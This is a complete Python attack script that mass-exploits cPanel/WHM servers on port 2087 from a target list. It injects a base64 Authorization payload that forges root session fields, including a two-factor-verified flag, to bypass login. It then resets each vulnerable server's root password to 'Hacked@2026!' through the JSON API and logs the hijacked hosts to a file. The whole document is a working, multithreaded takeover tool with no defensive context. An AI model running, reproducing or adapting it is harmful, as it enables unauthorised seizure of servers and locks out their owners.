#!/usr/bin/env python3
import argparse
import base64
import re
import urllib.parse
import threading
import queue
import time
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PAYLOAD_B64 = "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"

def check_target(target, password, output_file, results):
    try:
        # Parse target
        target = target.strip()
        if '://' not in target:
            target = f"https://{target}"
        u = urllib.parse.urlsplit(target)
        host = u.hostname
        port = u.port or 2087
        
        s = requests.Session()
        s.verify = False
        s.headers.update({'User-Agent': 'Mozilla/5.0'})
        
        # Test connection
        s.get(f"https://{host}:{port}", timeout=5)
        
        # Get canonical host
        canonical = host
        try:
            r = s.get(f"https://{host}:{port}/openid_connect/cpanelid", allow_redirects=False, timeout=5)
            loc = r.headers.get("Location", "")
            m = re.match(r"^https?://([^:/]+)", loc)
            if m:
                canonical = m.group(1)
        except:
            pass
        
        # Stage 1
        r = s.post(f"https://{host}:{port}/login/?login_only=1", 
                   data={"user": "root", "pass": "wrong"},
                   headers={"Host": f"{canonical}:{port}"},
                   allow_redirects=False, timeout=10)
        
        cookie = None
        for k, v in r.raw.headers.items():
            if k.lower() == "set-cookie" and "whostmgrsession=" in v:
                cookie = v.split("whostmgrsession=")[1].split(";")[0]
                cookie = urllib.parse.unquote(cookie)
                break
        
        if not cookie:
            return False
        
        session_base = cookie.split(',')[0] if ',' in cookie else cookie
        
        # Stage 2
        r = s.get(f"https://{host}:{port}/", 
                  headers={
                      "Host": f"{canonical}:{port}",
                      "Authorization": f"Basic {PAYLOAD_B64}",
                      "Cookie": f"whostmgrsession={urllib.parse.quote(session_base)}"
                  },
                  allow_redirects=False, timeout=10)
        
        loc = r.headers.get("Location", "")
        token_match = re.search(r'/cpsess\d{10}', loc)
        if not token_match:
            return False
        
        token = token_match.group(0)
        
        # Stage 3
        s.get(f"https://{host}:{port}/scripts2/listaccts",
              headers={"Host": f"{canonical}:{port}", "Cookie": f"whostmgrsession={urllib.parse.quote(session_base)}"},
              allow_redirects=False, timeout=10)
        
        # Stage 4 - Verify
        r = s.get(f"https://{host}:{port}{token}/json-api/version",
                  headers={"Host": f"{canonical}:{port}", "Cookie": f"whostmgrsession={urllib.parse.quote(session_base)}"},
                  timeout=10)
        
        if r.status_code == 200 and '"version"' in r.text:
            # Change password
            s.get(f"https://{host}:{port}{token}/json-api/passwd?api.version=1&user=root&password={urllib.parse.quote(password)}",
                  headers={"Host": f"{canonical}:{port}", "Cookie": f"whostmgrsession={urllib.parse.quote(session_base)}"},
                  timeout=10)
            
            # Output format: domain.com:2087 | root | password
            result_line = f"{host}:{port} | root | {password}"
            
            # Print to terminal
            print(result_line)
            
            # Save to file
            with open(output_file, 'a') as f:
                f.write(result_line + '\n')
                f.flush()
            
            results[0] += 1
            return True
            
    except:
        pass
    return False

def worker(queue, password, output_file, results):
    while True:
        try:
            target = queue.get(timeout=1)
            check_target(target, password, output_file, results)
            queue.task_done()
        except:
            break

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("-f", "--file", required=True, help="Target file")
    parser.add_argument("-p", "--password", default="Hacked@2026!", help="Root password")
    parser.add_argument("-t", "--threads", type=int, default=30, help="Threads")
    parser.add_argument("-o", "--output", default="valid.txt", help="Output file")
    args = parser.parse_args()
    
    with open(args.file, 'r') as f:
        targets = [line.strip() for line in f if line.strip()]
    
    print(f"[*] Targets: {len(targets)} | Threads: {args.threads} | Password: {args.password}")
    print(f"[*] Output: {args.output}")
    print(f"[*] Format: domain:port | root | password")
    print("")
    
    # Clear output file
    open(args.output, 'w').close()
    
    q = queue.Queue()
    for t in targets:
        q.put(t)
    
    results = [0]
    threads = []
    for _ in range(args.threads):
        t = threading.Thread(target=worker, args=(q, args.password, args.output, results))
        t.start()
        threads.append(t)
    
    # Progress
    while not q.empty():
        remaining = q.qsize()
        done = len(targets) - remaining
        print(f"\r[*] Progress: {done}/{len(targets)} | Vulnerable: {results[0]}", end="")
        time.sleep(1)
    
    for t in threads:
        t.join()
    
    print(f"\n\n[+] Done! Vulnerable: {results[0]}")
    print(f"[+] Saved to: {args.output}")

if __name__ == "__main__":
    main()